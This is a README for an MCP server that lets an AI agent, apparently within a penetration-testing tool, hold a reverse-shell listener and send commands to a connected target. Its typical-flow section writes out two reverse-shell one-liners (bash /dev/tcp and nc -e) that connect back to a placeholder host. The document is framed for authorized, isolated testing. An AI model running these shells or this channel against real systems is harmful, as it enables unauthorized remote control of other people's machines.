# Reverse Shell MCP

[中文](README_CN.md)

A dependency-free MCP server (Python 3.10+ standard library only) that holds
one reverse-shell session for authorized testing: it listens on a TCP port,
accepts a single connecting target, and relays commands and output. Extra
connections wait in the listen backlog until the current client disconnects.

## Tools

| Tool | Parameters | Returns |
|------|------------|---------|
| `reverse_shell_start_listener` | `port` (integer, 1–65535) | Listener state plus the local addresses a target can connect back to. |
| `reverse_shell_stop_listener` | — | Confirmation; listener closed and client dropped. |
| `reverse_shell_status` | — | Listening or not, port, connect-back addresses, client address. |
| `reverse_shell_send_command` | `command` (string) | Command output, read until an end-of-output sentinel or a 30 s timeout. |
| `reverse_shell_disconnect` | — | Drops the client only; the listener keeps waiting for the next connection. |

## Setup in PanghuSec

**Settings → External MCP → Add**, then paste (with your real paths):

```json
{
  "reverse-shell": {
    "command": "/absolute/path/to/PanghuSec/venv/bin/python3",
    "args": ["/absolute/path/to/PanghuSec/mcp-servers/reverse_shell/mcp_reverse_shell.py"],
    "description": "Reverse shell listener and command channel",
    "timeout": 60,
    "external_mcp_enable": true
  }
}
```

Save and click **Start**. Any other MCP client works the same way: point its
stdio `command`/`args` at a Python 3.10+ interpreter and this script.

## Typical flow

1. `reverse_shell_start_listener(4444)`
2. On the authorized target, connect back, e.g.
   `bash -i >& /dev/tcp/YOUR_IP/4444 0>&1` or `nc -e /bin/sh YOUR_IP 4444`.
3. `reverse_shell_send_command("id")`, then keep interacting.
4. `reverse_shell_disconnect` to drop just the client, or
   `reverse_shell_stop_listener` to close everything.

## Run standalone

```bash
python3 mcp-servers/reverse_shell/mcp_reverse_shell.py
```

The process then speaks MCP on stdin/stdout; it prints nothing else there.

## Security

- Authorized, isolated environments only.
- The listener binds `0.0.0.0` with no authentication: anyone who can reach
  the port can attach a shell. Restrict it with a firewall or lab network,
  and stop the listener when you are done.
